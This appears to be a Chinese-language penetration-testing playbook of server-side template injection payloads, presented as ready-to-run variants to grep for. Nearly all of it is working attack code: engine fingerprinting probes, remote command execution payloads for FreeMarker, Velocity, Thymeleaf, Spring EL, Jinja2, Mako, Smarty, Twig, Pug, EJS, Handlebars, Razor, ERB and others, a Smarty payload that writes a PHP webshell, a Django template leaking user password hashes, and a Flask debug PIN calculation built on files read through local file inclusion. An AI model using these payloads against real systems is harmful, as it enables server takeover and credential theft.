# payload 原文 · ssti-playbook

> 来源：DJ 原包 ssti-playbook.md，代码块原样搬入（22 块 / 117 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 1.1 探测表达式

```text
{{7*7}}            → 49 (Jinja2/Twig/Velocity)
${7*7}             → 49 (FreeMarker/Velocity/Spring EL)
<%= 7*7 %>         → 49 (ERB/EJS)
#{7*7}             → 49 (Ruby/Pug)
{7*7}              → 49 (Smarty)
{{7*'7'}}          → 7777777 (Jinja2) / 49 (Twig) — 区分 Jinja2 vs Twig
${{7*7}}           → 49 (Handlebars)
{{= 7*7}}          → 49 (doT.js)
{{7*7}}7*7         → 49 (Smarty, 区分)
```


## 2.1 FreeMarker

```java
<#assign cmd="freemarker.template.utility.Execute"?new()> ${cmd("id")}
<#assign cmd="freemarker.template.utility.ObjectConstructor"?new()> ${cmd("java.lang.ProcessBuilder",["id"]).start()}
# 内置函数
${"freemarker.template.utility.Execute"?new()("id")}
# 老版本
#{7*7}
```


## 2.2 Velocity

```java
#set($e="exp")
$e.class.forName("java.lang.Runtime").getMethod("exec",$e.getClass()).invoke($e.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")
# ClassTool
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```


## 2.3 Thymeleaf

```text
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

```text
fragment::__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

```text
GET /path/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```


## 2.4 Spring SpEL

```text
${T(java.lang.Runtime).getRuntime().exec("id")}
#{T(java.lang.Runtime).getRuntime().exec("id")}
${7*7}
```


## 3.1 Jinja2（Flask — 最常见）

```python
# 检测
{{7*7}}                    → 49
{{7*'7'}}                  → 7777777

# RCE
{{''.__class__.__mro__[1].__subclasses__()}}
# 找到 subprocess.Popen / os._wrap_close / warnings.catch_warnings

# 经典 RCE
{{''.__class__.__mro__[1].__subclasses__()[XXX]('id',shell=True,stdout=-1).communicate()[0].strip()}}

# config / config.items
{{config}}
{{config.items()}}

# request 对象
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['current_app'].config}}

# lipsum
{{lipsum.__globals__['os'].popen('id').read()}}

# cycler
{{cycler.__init__.__globals__.os.popen('id').read()}}

# url_for
{{url_for.__globals__['__builtins__']['__import__']('os').popen('id').read()}}

# get_flashed_messages
{{get_flashed_messages.__globals__.__builtins__.eval("exec('import os;os.system(\"id\")')")}}
```


## 3.2 Flask PIN 计算（debug 模式开启 + LFI）

```python
# 计算公式（Flask >= 0.10）
import hashlib
probably_public_bits = [
    username,                  # /etc/passwd 中 flask 用户名
    'flask.app',               # modname
    'Flask',                   # appname
    '/usr/lib/python3.x/site-packages/flask/app.py'  # moddir
]
private_bits = [
    mac_address_decimal,       # /sys/class/net/eth0/address 转 10 进制
    machine_id                 # /etc/machine-id + /proc/self/cgroup
]
h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    h.update(bit.encode())
print(h.hexdigest())  # PIN 码
```


## 3.3 Mako（Python）

```text
${self.module.cache.util.os.system('id')}
${self.module.runtime.util.os.system('id')}
${self.module.cache.util.__builtins__['eval']('import os;os.system("id")')}
```


## 3.4 Django Template

```python
{% load log %}{% get_admin_log 1 as log %}{% for e in log %}
{{e.change_message}}{{e.user.password}}
{% endfor %}
```


## 4.1 Smarty

```php
{php}system('id');{/php}             # Smarty 2
{system('id')}                        # Smarty 3+
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}
```


## 4.2 Twig

```php
{{7*7}}
{{7*'7'}}                            # 49（不区分）
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}  # Twig 1.x
{{['id']|filter('system')}}          # Twig 2.x
```


## 5.1 Pug

```javascript
#{7*7}
#{global.process.mainModule.require('child_process').execSync('id')}
```


## 5.2 EJS

```javascript
<%= 7*7 %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
```


## 5.3 Handlebars

```javascript
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```


## 5.4 doT.js

```javascript
{{= global.process.mainModule.require('child_process').execSync('id') }}
```


## 6.1 Razor

```csharp
@{ var p = new System.Diagnostics.Process(); }
@{ p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c id"; p.StartInfo.RedirectStandardOutput = true; p.Start(); }
@p.StandardOutput.ReadToEnd()
```


## 6.2 ASP.NET MVC

```csharp
<%@ System.Diagnostics.Process.Start("cmd.exe","/c id") %>
```


## 7.1 Ruby ERB

```ruby
<%= `id` %>
<%= system('id') %>
<%= IO.popen('id').read %>
```


## 7.2 Elixir EEx

```elixir
<%= :os.cmd('id') %>
<%= System.cmd("id", []) %>
```


## 7.3 Go text/template

```go
{{.}}  // 不支持 RCE，但可能泄露上下文
```
